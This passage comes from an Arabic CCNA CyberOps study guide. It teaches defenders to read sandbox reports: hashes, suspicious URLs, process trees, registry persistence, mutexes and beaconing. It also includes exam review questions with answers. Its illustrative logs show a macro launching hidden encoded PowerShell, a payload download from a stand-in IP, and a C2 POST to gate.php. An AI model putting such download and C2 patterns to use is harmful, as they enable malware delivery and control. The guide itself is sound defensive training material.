| imphash | 32 حرفاً | Hash لجدول الاستيرادات في ملف PE؛ يجمع عينات من العائلة نفسها |

**كيف يستخدم المحلل الـ Hashes من التقرير؟**

1. **التعريف:** البحث بـ SHA-256 في خدمات الاستخبارات ليعرف هل العينة معروفة وأي عائلة.
2. **البحث في البيئة:** البحث عن الـ Hash في الـ EDR والـ SIEM لمعرفة الأجهزة التي تحمل الملف (IOC sweep).
3. **الحظر:** إضافة الـ Hash إلى قائمة الحظر في منصة الحماية (Simple Custom Detection في Cisco Secure Endpoint مثلاً).
4. **الملفات المُسقطة (Dropped files):** التقرير يعطي Hashes للملفات التي أنشأتها العينة أيضاً، وهي مؤشرات إضافية.
5. **التحقق من الهوية:** Hash الملف في التقرير يجب أن يطابق Hash الملف الذي رُفع، وإلا فأنت تقرأ تقريراً لعينة أخرى.

**حدود الـ Hash:** أسفل هرم الألم؛ المهاجم يعيد بناء الملف فيتغير الـ Hash. لذلك الـ Fuzzy hash والـ imphash يساعدان على ربط النسخ المتشابهة.

```mermaid
flowchart LR
    S["عينة مشبوهة"] --> SB["Sandbox"]
    SB --> H["Hashes: SHA-256، MD5، SSDEEP"]
    H --> TI["بحث في الاستخبارات"]
    H --> SW["بحث في الـ EDR/SIEM"]
    H --> BL["قائمة حظر"]
    SB --> D["Hashes للملفات المُسقطة"] --> SW
```

#### مثال عملي

مقتطف من قسم «معلومات العينة» في تقرير Sandbox (تمثيلي، والقيم توضيحية):

```text
Sample:        Invoice_0314.docm
Type:          Microsoft Word 2007+ (macro-enabled)
Size:          48,211 bytes
MD5:           6f1ed002ab5595859014ebf0951522d9
SHA-1:         3c4e9a0d7b2f8e1a6c5d4b3a2f1e0d9c8b7a6f5e
SHA-256:       a3f1c5e7b9d1f3a5c7e9b1d3f5a7c9e1b3d5f7a9c1e3b5d7f9a1c3e5b7d9f1a3
SSDEEP:        768:Xq3kLm9...:Xq3kL
Threat Score:  95/100   Verdict: Malicious
Dropped files:
  C:\Users\admin\AppData\Local\Temp\rt.exe  SHA-256: 9b2d4f6a8c0e2b4d6f8a0c2e4b6d8f0a2c4e6b8d0f2a4c6e8b0d2f4a6c8e0b2d
```

ثم على محطة المحلل، التحقق من أن العينة المرفوعة هي نفسها:

```bash
$ sha256sum Invoice_0314.docm
a3f1c5e7b9d1f3a5c7e9b1d3f5a7c9e1b3d5f7a9c1e3b5d7f9a1c3e5b7d9f1a3  Invoice_0314.docm
```

```powershell
PS> Get-FileHash .\Invoice_0314.docm -Algorithm SHA256
```

الآن يبحث بالـ SHA-256 للمستند **ولـ `rt.exe`** في الـ EDR: المستند وصل إلى 14 صندوق بريد، و`rt.exe` يوجد على جهازين، فيبدأ الاحتواء بهما.

#### الأخطاء الشائعة

- **البحث بـ Hash المستند فقط** ونسيان Hashes الملفات المُسقطة.
- **خلط أطوال الـ Hashes:** 32 = MD5، 40 = SHA-1، 64 = SHA-256.
- **رفع ملفات حساسة إلى Sandbox عام** فتصبح متاحة لآخرين؛ ابحث بالـ Hash أولاً واستخدم Sandbox خاصاً للمستندات الداخلية.
- **الاعتقاد أن عدم وجود الـ Hash في الاستخبارات يعني أن الملف آمن:** قد يكون جديداً أو معدلاً.
- **الاعتماد على MD5 لإثبات سلامة الدليل** بدلاً من SHA-256.

#### استكشاف الأعطال

1. **الـ Hash المحسوب لا يطابق التقرير:** ربما فُك ضغط الأرشيف أو تغير الملف عند النقل (تحويل نهايات الأسطر مثلاً)؛ احسب على الملف الأصلي.
2. **الـ Hash غير معروف في أي مكان:** استخدم SSDEEP/imphash للبحث عن عينات متشابهة، واعتمد على التحليل السلوكي في التقرير.
3. **الحظر بالـ Hash لم يمنع الإصابة:** المهاجم يولد نسخة جديدة لكل ضحية؛ انتقل إلى الحظر بالسلوك أو الشهادة أو المسار.
4. **أداة الحماية لا تقبل MD5:** بعض المنصات تقبل SHA-256 فقط؛ استخدمه دائماً للحظر.

#### نقاط مهمة للامتحان

- تقرير الـ Sandbox يعطي Hashes للعينة وللملفات المُسقطة.
- MD5 = 32 حرفاً، SHA-1 = 40، SHA-256 = 64.
- SHA-256 هو المعيار للمشاركة والحظر؛ MD5 وSHA-1 ضعيفان تصادمياً.
- الـ Fuzzy hash (SSDEEP) يقيس التشابه؛ والـ Hash التشفيري يتغير كلياً بأي تعديل.
- استخدم الـ Hash للبحث في البيئة كلها (IOC sweep) وللحظر.

#### أسئلة مراجعة

1. قيمة مكونة من 64 حرفاً سداسياً في تقرير. أي خوارزمية على الأرجح؟
   <details><summary>الإجابة</summary>SHA-256.</details>
2. لماذا تبحث عن Hashes الملفات المُسقطة وليس العينة فقط؟
   <details><summary>الإجابة</summary>لأن الأجهزة المصابة قد تحمل الـ Payload المُسقطة دون المستند الأصلي (حُذف أو جاء من مصدر آخر)، فهي مؤشرات إضافية للنطاق.</details>
3. ما فائدة SSDEEP مقارنة بـ SHA-256؟
   <details><summary>الإجابة</summary>يقيس درجة التشابه بين ملفات، فيربط النسخ المعدلة قليلاً من العائلة نفسها، بينما يتغير SHA-256 كلياً بأي تعديل.</details>
4. لماذا يجب الحذر من رفع مستند داخلي إلى Sandbox عام؟
   <details><summary>الإجابة</summary>لأن العينات المرفوعة قد تصبح متاحة لمشتركين آخرين، فيتسرب محتوى المستند الحساس؛ الأفضل البحث بالـ Hash أولاً أو استخدام Sandbox خاص.</details>
5. لماذا يُعد الحظر بالـ Hash دفاعاً محدوداً؟
   <details><summary>الإجابة</summary>لأن المهاجم يغير الملف بسهولة (بايت واحد) فيتغير الـ Hash؛ وهو في أسفل هرم الألم.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Reading a sandbox (detonation chamber) report: hashes, URLs, and the systems, events and networking sections](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-05-sandbox-report-hashes-urls/README.md) — المستوى الأساسي.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.7.a.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.7.b"></a>
### 3.7.b — تقرير الـ Sandbox: عناوين URL

#### الشرح

القسم الشبكي في تقرير الـ Sandbox يسرد **عناوين URL** التي طلبتها العينة أو حاولت طلبها. والـ URL من أغنى المؤشرات: يكشف **مكان تنزيل الـ Payload التالية (Stage 2)**، و**Server القيادة والتحكم (C2)**، و**مكان إرسال البيانات المسروقة**. ويجب أن تعرف تشريح الـ URL لتقرأه بدقة:

```text
https://user@cdn-update.example.net:8443/api/v2/gate.php?id=FIN-PC-015&k=7f3a#x
\___/   \__/ \____________________/ \__/\________________/\_____________________/\/
scheme  user        host            port       path               query        fragment
```

**ماذا تبحث عنه في الـ URLs؟**

| العلامة | لماذا مريبة |
|---|---|
| عنوان IP مباشر بدل نطاق (`http://198.51.100.23/a.bin`) | الخدمات الشرعية نادراً ما تستخدم IP خاماً |
| نطاق حديث التسجيل أو بأحرف عشوائية (`xk2q9vbz.example.net`) | نطاقات مولدة آلياً (DGA) أو قصيرة العمر |
| Port غير قياسي (`:8443`، `:4444`) | خدمة غير معتادة |
| امتداد تنفيذي في المسار (`.exe`، `.ps1`، `.hta`، `.dll`) | تنزيل Payload |
| مسارات نمطية لأطر C2 (`/gate.php`، `/submit`، `/pixel.gif` بقيم مرمزة) | Beaconing |
| معاملات تحمل اسم الجهاز أو مفتاحاً (`?id=FIN-PC-015`) | تسجيل الضحية لدى الـ C2 |
| خدمات شرعية مستغلة (تخزين سحابي، Pastebin، GitHub raw) | تهرب عبر سمعة جيدة |
| تشابه نطاق مع علامة معروفة (`micros0ft-update.example.com`) | انتحال (Typosquatting) |
| URL قصير (Shortener) يعيد التوجيه | إخفاء الوجهة النهائية |

**الفرق بين ما طلبته العينة وما وصل:** التقرير قد يُظهر طلبات DNS لنطاقات **لم تُحل** (NXDOMAIN)، وهذا شائع في خوارزميات توليد النطاقات (DGA) حيث تجرب العينة مئات النطاقات حتى تجد واحداً مسجلاً. كما أن بعض الـ Sandboxes تحاكي الإنترنت (مثل INetSim) فترد على كل شيء، فيظهر «نجاح» وهمي.

**كيف تُستخدم الـ URLs؟** إضافتها إلى قوائم الحظر في الـ Proxy والـ DNS (مثل Cisco Umbrella) والـ Firewall، والبحث عنها في سجلات الـ Proxy لمعرفة من وصل إليها فعلاً، ومشاركتها كمؤشرات. وعند المشاركة تُكتب **«مُعطلة» (Defanged)** لتجنب النقر الخطأ: `hxxps://cdn-update[.]example[.]net/api`.

```mermaid
sequenceDiagram
    participant D as المستند
    participant P as powershell.exe
    participant S2 as Stage 2 URL
    participant C2 as C2 URL
    D->>P: ماكرو يشغل PowerShell
    P->>S2: GET http://198.51.100.23/a.bin
    S2-->>P: حمولة rt.exe
    P->>C2: POST https://cdn-update.example.net:8443/api/v2/gate.php
    C2-->>P: أوامر
```

#### مثال عملي

قسم الشبكة في تقرير Sandbox (تمثيلي):

```text
DNS Queries:
  cdn-update.example.net        A     198.51.100.23
  qz7xk1v0p.example.org         A     NXDOMAIN
  rk2v8zqa3.example.org         A     NXDOMAIN
HTTP Requests:
  GET  http://198.51.100.23/a.bin                         200  application/octet-stream  221,184 bytes
  POST https://cdn-update.example.net:8443/api/v2/gate.php 200  (TLS, SNI: cdn-update.example.net)
  GET  https://docs.example.com/                          200  (connectivity check)
```

التفسير:

- `http://198.51.100.23/a.bin`: تنزيل Payload من IP مباشر، بنوع محتوى ثنائي، والحجم يطابق `rt.exe` المُسقط ← **Stage 2**.
- `gate.php` على Port غير قياسي عبر TLS ← **C2**.
- نطاقات NXDOMAIN عشوائية ← سلوك DGA احتياطي.
- `docs.example.com` ← فحص اتصال بالإنترنت (تفعله برامج ضارة كثيرة)، وليس مؤشراً ضاراً بنفسه؛ لا تحظره.

ثم البحث في سجل الـ Proxy عن أي جهاز طلب `/api/v2/gate.php` أو `198.51.100.23`.

#### الأخطاء الشائعة

- **حظر كل URL في التقرير** بما فيها نطاقات شرعية تُستخدم لفحص الاتصال أو جمع الوقت، فتتعطل خدمات.
- **النقر على URL ضار** أثناء التحليل بدل استخدام أدوات آمنة؛ استخدم الصيغة المعطلة.
- **تجاهل نطاقات NXDOMAIN** وهي قد تُسجل لاحقاً وتصبح نشطة.
- **حظر النطاق دون المسار في خدمة مشتركة** (مثل تخزين سحابي) فيتعطل العمل؛ احظر المسار الدقيق إن أمكن.
- **عدم الانتباه إلى أن HTTPS يخفي المسار** عن أدوات الشبكة التي لا تفك التشفير؛ الـ SNI يظهر النطاق فقط.

#### استكشاف الأعطال

1. **الـ Sandbox لا يُظهر أي اتصال:** ربما العينة تكشف البيئة الافتراضية (Sandbox evasion) أو تنتظر مدة طويلة أو تحتاج تفاعلاً؛ أعد التشغيل بمدة أطول أو بيئة مختلفة.
2. **URL ظهر في التقرير ولا يظهر في سجلات الـ Proxy:** ربما الأجهزة لا تمر بالـ Proxy (اتصال مباشر)؛ تحقق في سجلات الـ Firewall والـ DNS.
3. **حظر النطاق أوقف تطبيقاً شرعياً:** راجع هل النطاق خدمة مشتركة، واستبدل الحظر بقاعدة أدق.
4. **الـ URL يعيد توجيهاً متعدداً:** تتبع السلسلة كاملة في الـ PCAP المرفق بالتقرير.

#### نقاط مهمة للامتحان

- الـ URLs في التقرير تكشف Stage 2 والـ C2 ونقاط التسريب.
- علامات الخطر: IP خام، Port غير قياسي، امتداد تنفيذي، نطاق عشوائي أو حديث، معاملات تعريف الضحية.
- NXDOMAIN متعدد لنطاقات عشوائية = DGA.
- شارك الـ URLs بصيغة معطلة `hxxp` و`[.]`.
- ليس كل URL في التقرير ضاراً؛ فحوص الاتصال لنطاقات شرعية شائعة.

#### أسئلة مراجعة

1. في التقرير: `GET http://203.0.113.9/update/svc.ps1`. لماذا هو مريب؟
   <details><summary>الإجابة</summary>تنزيل PowerShell Script من عنوان IP مباشر دون نطاق، وهو نمط تنزيل Payload لاحقة.</details>
2. ماذا تعني عشرات استعلامات DNS لنطاقات عشوائية الأحرف تنتهي بـ NXDOMAIN؟
   <details><summary>الإجابة</summary>خوارزمية توليد نطاقات (DGA) تبحث عن نطاق C2 مسجل.</details>
3. لماذا تُكتب المؤشرات بصيغة `hxxps://example[.]net`؟
   <details><summary>الإجابة</summary>لتعطيلها (Defang) حتى لا تُفتح بالنقر أو تتحول إلى Links نشطة بالخطأ.</details>
4. ما الجزء الذي يظهر من URL في اتصال HTTPS لأداة شبكة لا تفك التشفير؟
   <details><summary>الإجابة</summary>اسم النطاق عبر الـ SNI في رسالة Client Hello (وفي استعلام DNS)، أما المسار والمعاملات فمشفرة.</details>
5. التقرير يُظهر طلباً إلى نطاق شرعي معروف قبل الاتصال بالـ C2. ما تفسيره الأرجح؟
   <details><summary>الإجابة</summary>فحص اتصال بالإنترنت أو كشف بيئة التحليل؛ لا يُحظر النطاق الشرعي.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Reading a sandbox (detonation chamber) report: hashes, URLs, and the systems, events and networking sections](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-05-sandbox-report-hashes-urls/README.md) — المستوى الأساسي.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.7.b.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.7.c"></a>
### 3.7.c — تقرير الـ Sandbox: الأنظمة والأحداث والشبكة (Systems, events, and networking)

#### الشرح

البند الأخير في تفسير تقرير الـ Sandbox يجمع ثلاثة أقسام كبيرة:

**1) النظام (Systems):** وصف البيئة التي فُجرت فيها العينة: نظام التشغيل وإصداره (مثل Windows 10 64-bit)، والبرمجيات المثبتة (Office، Adobe Reader)، ومدة التشغيل، واسم المستخدم. هذا مهم لأن عينة لا تفعل شيئاً على Windows 11 قد تكون فعالة على Windows 7، أو تحتاج إصدار Office معيناً. كذلك قد تفحص العينة **علامات البيئة الافتراضية** (أسماء أجهزة VMware، وقلة الملفات الحديثة، وصغر حجم القرص) فتتوقف؛ والتقرير قد يذكر «Anti-VM/Sandbox evasion detected».

**2) الأحداث (Events):** ما فعلته العينة على النظام:

- **شجرة العمليات (Process tree):** أي عملية أنشأت أي عملية، مع سطور الأوامر.
- **نشاط الملفات:** ملفات أُنشئت أو عُدلت أو حُذفت (Dropped files).
- **نشاط الـ Registry:** مفاتيح بقاء (Run، Services)، وتعطيل ميزات أمنية.
- **حقن العمليات واستدعاءات API مشبوهة:** `VirtualAllocEx` و`WriteProcessMemory` و`CreateRemoteThread`.
- **Mutex:** كائن مزامنة باسم فريد تستخدمه العينة لئلا تعمل نسختان؛ اسمه مؤشر جيد للعائلة.
- **المؤشرات السلوكية (Behavioral indicators):** قواعد يطابقها الـ Sandbox بدرجة خطورة وثقة، وغالباً مع ربط بتقنيات MITRE ATT&CK.

**3) الشبكة (Networking):** استعلامات DNS، واتصالات TCP/UDP بالعناوين والـ Ports، وطلبات HTTP/HTTPS، وبصمات TLS (مثل JA3)، وملف PCAP كامل للتنزيل والتحليل في Wireshark.

**درجة التهديد (Threat score):** تجمع الدرجات من المؤشرات. Cisco Secure Malware Analytics مثلاً يعرض **Threat Score** مع قائمة **Behavioral Indicators** لكل منها درجة ثقة (Confidence) وخطورة (Severity)؛ والدرجة العالية لا تعني بالضرورة أن العينة ضارة 100%، والمنخفضة لا تعني أنها آمنة (التهرب).

| قسم التقرير | السؤال الذي يجيب عنه | مثال |
|---|---|---|
| النظام | في أي بيئة شُغلت؟ | Windows 10 x64، Office 2016، 5 دقائق |
| العمليات | ماذا شُغل وبأي ترتيب؟ | WINWORD ← powershell ← rt.exe |
| الملفات | ماذا أُنشئ؟ | `%TEMP%\rt.exe` |
| الـ Registry | كيف يبقى؟ | `HKCU\...\Run\Updater` |
| المؤشرات السلوكية | ما التقنيات؟ | حقن عملية، تعطيل Defender |
| الشبكة | إلى أين اتصل؟ | DNS + HTTP + C2 |
| الحكم والدرجة | ما الخلاصة؟ | 95/100 ضار |

```mermaid
flowchart TD
    W["WINWORD.EXE (PID 2140)"] --> P["powershell.exe -nop -w hidden -enc ... (PID 3312)"]
    P --> R["rt.exe (PID 3560)"]
    R --> E["explorer.exe ← حقن CreateRemoteThread"]
    R --> REG["Registry: HKCU\\...\\Run\\Updater"]
    R --> NET["TCP 198.51.100.23:8443"]
```

#### مثال عملي

مقتطف من قسم الأحداث في تقرير Sandbox (تمثيلي):

```text
Environment: Windows 10 Enterprise x64 (build 19045), Office 2016, run time 300 s
Behavioral Indicators:
  [Sev 90 | Conf 95] Office document launched a scripting engine         (T1204.002, T1059.001)
  [Sev 80 | Conf 90] Process injected code into explorer.exe              (T1055)
  [Sev 75 | Conf 85] Registry Run key persistence created                 (T1547.001)
  [Sev 60 | Conf 70] Attempted to disable Windows Defender real-time      (T1562.001)
Processes:
  2140 WINWORD.EXE  "C:\...\Invoice_0314.docm"
  3312  └ powershell.exe -nop -w hidden -enc SQBFAFgA...
  3560     └ C:\Users\admin\AppData\Local\Temp\rt.exe
Registry:
  SET HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater = "C:\Users\admin\AppData\Roaming\upd\rt.exe"
Mutex: Global\mtx_8f2c19ab
Network:
  TCP 10.0.2.15:49701 -> 198.51.100.23:8443  (TLS)  beacon interval ~60 s
```

الخلاصة التحليلية للمحلل: (1) سلسلة التنفيذ: مستند ← PowerShell مخفي ← Payload؛ (2) آليات البقاء: مفتاح Run باسم `Updater`؛ (3) التهرب: حقن في `explorer.exe` ومحاولة تعطيل Defender؛ (4) الـ C2: `198.51.100.23:8443` بنبضة كل 60 ثانية. ومنها تُستخرج مؤشرات للبحث: اسم المفتاح والمسار والـ Mutex والعنوان ونمط النبضة.

#### الأخطاء الشائعة

- **الاكتفاء بالدرجة والحكم** دون قراءة المؤشرات وشجرة العمليات.
- **إهمال قسم البيئة:** «لا سلوك» قد يعني أن العينة لم تجد البيئة المناسبة.
- **نسيان أن الـ Sandbox يحاكي الإنترنت أحياناً** فتظهر ردود غير حقيقية.
- **عدم تحويل نتائج التقرير إلى إجراءات:** بحث، حظر، إزالة آلية البقاء من الأجهزة المصابة.
- **الخلط بين الأحداث على الـ Sandbox وعلى الجهاز الحقيقي:** التقرير يصف بيئة التحليل؛ تأكد بالـ EDR مما حدث فعلاً عندك.

#### استكشاف الأعطال

1. **العينة لم تُظهر سلوكاً:** جرب نظاماً أقدم أو إصدار Office مختلفاً، ومدة أطول، ومحاكاة تفاعل المستخدم، وتعطيل كشف الـ VM إن كان الـ Sandbox يدعم ذلك.
2. **العينة تحتاج كلمة مرور (مستند محمي):** معظم الـ Sandboxes تسمح بإدخالها عند الرفع.
3. **الـ PCAP المرفق مشفر:** ابحث عن ملف مفاتيح TLS إن وفرته البيئة، أو اعتمد على الـ SNI وبصمات TLS.
4. **مؤشرات متضاربة (درجة منخفضة مع سلوك خطير):** اعتمد على السلوك وارفع العينة لتحليل أعمق (يدوي/عكسي).

#### نقاط مهمة للامتحان

- تقرير الـ Sandbox: البيئة، والمؤشرات السلوكية بدرجات، وشجرة العمليات، والملفات، والـ Registry، والـ Mutex، والشبكة، وPCAP.
- Cisco Secure Malware Analytics (Threat Grid سابقاً) يعرض Threat Score ومؤشرات سلوكية.
- العينات قد تتهرب من الـ Sandbox بكشف البيئة الافتراضية أو بالانتظار.
- مفاتيح Run والخدمات والمهام المجدولة = بقاء؛ CreateRemoteThread/WriteProcessMemory = حقن.
- حوّل التقرير إلى مؤشرات وإجراءات احتواء.

#### أسئلة مراجعة

1. في التقرير: `SET HKCU\...\CurrentVersion\Run\Updater`. ماذا يعني؟
   <details><summary>الإجابة</summary>آلية بقاء: تشغيل البرنامج تلقائياً عند كل تسجيل دخول للمستخدم.</details>
2. ما الغرض من الـ Mutex في البرامج الضارة، ولماذا يفيد المحلل؟
   <details><summary>الإجابة</summary>يمنع تشغيل نسختين على الجهاز نفسه؛ واسمه الفريد مؤشر يمكن البحث عنه لكشف الإصابة أو ربط العائلة.</details>
3. عينة لم تُظهر أي نشاط خلال 60 ثانية في الـ Sandbox. هل هي آمنة؟
   <details><summary>الإجابة</summary>ليس بالضرورة؛ قد تتهرب بكشف البيئة الافتراضية أو تنتظر مدة أطول أو تحتاج تفاعلاً أو بيئة برمجية محددة.</details>
4. ما دلالة استدعاءات `WriteProcessMemory` ثم `CreateRemoteThread` على عملية أخرى؟
   <details><summary>الإجابة</summary>حقن كود في عملية أخرى (Process injection) للاختباء داخل عملية شرعية.</details>
5. لماذا يُعد قسم البيئة مهماً عند تفسير التقرير؟
   <details><summary>الإجابة</summary>لأن سلوك العينة يعتمد على نظام التشغيل والبرمجيات المثبتة؛ فالنتيجة قد لا تنطبق على بيئتك، وغياب السلوك قد يعود إلى بيئة غير مناسبة.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Reading a sandbox (detonation chamber) report: hashes, URLs, and the systems, events and networking sections](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-05-sandbox-report-hashes-urls/README.md) — المستوى الأساسي.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.7.c.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

